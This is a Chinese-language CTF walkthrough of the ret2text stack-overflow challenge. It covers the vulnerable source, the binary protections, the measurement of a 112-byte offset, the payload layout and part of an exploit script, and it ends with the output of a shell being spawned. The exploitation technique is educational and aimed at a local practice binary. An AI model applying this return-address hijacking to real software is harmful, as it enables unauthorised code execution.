# 第 1 题 · ret2text

> 题目来源：[ctf-wiki/ctf-challenges · bamboofox-ret2text](https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2text/bamboofox-ret2text)
> 教程：[CTF-Wiki · 基础 ROP · ret2text](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/#ret2text)
> 纯本地教学，不连接任何真实目标。

## 1. 题目与源码

| 文件 | 说明 |
|---|---|
| `ret2text.c` | 原题源码（题库提供） |
| `ret2text` | 原版 32 位二进制 |
| `exploit_ret2text.py` | 我的脚本（地址从 ELF 算出，不写死） |

源码要点：

```c
void secure(void) {
    int secretcode, input;
    srand(time(NULL));
    secretcode = rand();
    scanf("%d", &input);
    if (input == secretcode)      // ← 正常情况永远进不去
        system("/bin/sh");
}

int main(void) {
    char buf[100];
    ...
    printf("There is something amazing here, do you know anything?\n");
    gets(buf);                    // ← 溢出点
    ...
}
```

## 2. 保护

```bash
pwn checksec ./ret2text
```

```
Arch:     i386-32-little
RELRO:    Partial RELRO
Stack:    No canary found
NX:       NX enabled
PIE:      No PIE (0x8048000)
```

无 canary、无 PIE、NX 开启 —— 不能写 shellcode，但地址固定，正好适合 ret2text。

## 3. 原理

`secure()` 想要执行 `system("/bin/sh")`，必须先通过 `input == secretcode` 这个随机数判断，
正常输入不可能满足。但机器码在 `0x0804863a` 处已经是「把 `/bin/sh` 当参数、调用 `system`」：

```
8048635: cmp    eax, [ebp-0xc]
8048638: jne    8048646 <secure+0x49>      ← 不等就跳过
804863a: mov    DWORD PTR [esp], 0x8048763 ← ★ 直接从这里开始执行
8048641: call   8048490 <system@plt>
```

**把返回地址改成 `secure+0x3d`，就绕过了判断。** 这就是 ret2text：跳到 .text 里现成的代码。

## 4. 分析步骤（可复跑）

```bash
# ① 确认 win 那段代码在哪儿
objdump -d -M intel --disassemble=secure ret2text | grep -B2 -A3 '0x8048763'

# ② 三种方式确认地址
nm ret2text | grep -w secure          # 080485fd T secure
readelf -s ret2text | grep -w secure  # 32: 080485fd 19 FUNC GLOBAL DEFAULT 12 secure

# ③ 确认 "/bin/sh" 字符串
strings -t x ret2text | grep '/bin/sh'   # 763 /bin/sh → 文件偏移 0x763 + 0x8048000 = 0x8048763
```

## 5. 偏移怎么来的（112）

`main` 里 `gets` 的缓冲区是用 `esp` 定位的：

```
80486a7: lea    eax,[esp+0x1c]
80486ae: call   gets@plt
```

因为 `main` 开头有 `and esp,0xfffffff0`（16 字节对齐、向下取整），
**缓冲区到返回地址的距离会随启动时的栈对齐浮动**，不能靠"数变量"想当然。

实测方法（用和 pwntools 相同的启动环境，避免 gdb 自己注入的环境变量改变对齐）：

```bash
ulimit -c unlimited
cd /tmp && cp /mnt/e/ROP/answer/01-ret2text/ret2text .
python3 -c "
from pwn import *
p = process('./ret2text'); p.recv(timeout=2)
p.sendline(cyclic(200)); p.wait()"          # 崩溃并留下 core

gdb -nx -q -batch ./ret2text core -ex 'printf "EIP=%#x\n",$eip'
# EIP=0x62616164
python3 -c "from pwn import cyclic_find; print(cyclic_find(0x62616164))"
# 112
```

> 注意：core 要落在 Linux 原生文件系统（`/mnt/e` 上会写出坏 core）。

`objdump` 也能佐证：`buf` 在 `ebp-0x6c`，`0x6c + 4 = 112`。

## 6. payload 结构

```
低地址                                                      高地址
┌──────────────────────┬──────────────┬──────────────────────────┐
│  'A' × 112           │ p32(0x804863a)│  (无所谓)                │
│  填满 buf[100] +     │ 覆盖返回地址  │                          │
│  saved ebp           │ → secure+0x3d │                          │
└──────────────────────┴──────────────┴──────────────────────────┘
      buf 起始              ebp            ebp+4
```

## 7. 脚本与运行

```bash
cd answer/01-ret2text
python3 exploit_ret2text.py
```

脚本没有写死 `0x804863a`，而是用 capstone 反汇编 `secure`，找出
「把 `/bin/sh` 地址写进 `[esp]`」的那条 `mov`，它的地址就是跳转目标：

```python
for ins in md.disasm(elf.read(start, size), start):
    if ins.mnemonic == 'mov' and '[esp]' in ins.op_str and hex(sh_addr) in ins.op_str:
        return ins.address, sh_addr
```

实测输出：

```
[+] secure    = 0x80485fd
[+] "/bin/sh" = 0x8048763
[+] 跳转目标  = 0x804863a      ← 与参考答案硬编码值一致
[*] payload 结尾 = b'AAAA:\x86\x04\x08'
$ id
uid=1000(roya) ...
```

## 8. 坑

1. **参考答案是 Python 2 写法**：`'A' * 112 + p32(...)` 在 py3 下 `str + bytes` 直接 TypeError，必须写 `b'A' * 112`。
2. **偏移别照抄 112**：`and esp,-16` 会让它与环境有关，换机器要重测。
3. 二进制里 `secure` 是**有条件**的后门，直接 `elf.symbols['secure']` 跳进去没用，必须跳到它内部。

## 9. 32 位 / 64 位差异

| | 32 位（本题） | 64 位 |
|---|---|---|
| 返回地址 | 4 字节 `p32` | 8 字节 `p64` |
| 跳函数内部 | 直接改返回地址即可 | 同样可以，但要注意 16 字节栈对齐 |
| 地址中的 `\x00` | 32 位地址形如 `0x0804863a`，打包后无 `\x00` | `p64` 会补 4 个 `\x00`，`gets`/`strcpy` 会截断 → 改用 `read` |
| 参数传递 | 压栈 | 寄存器（rdi/rsi/...） |
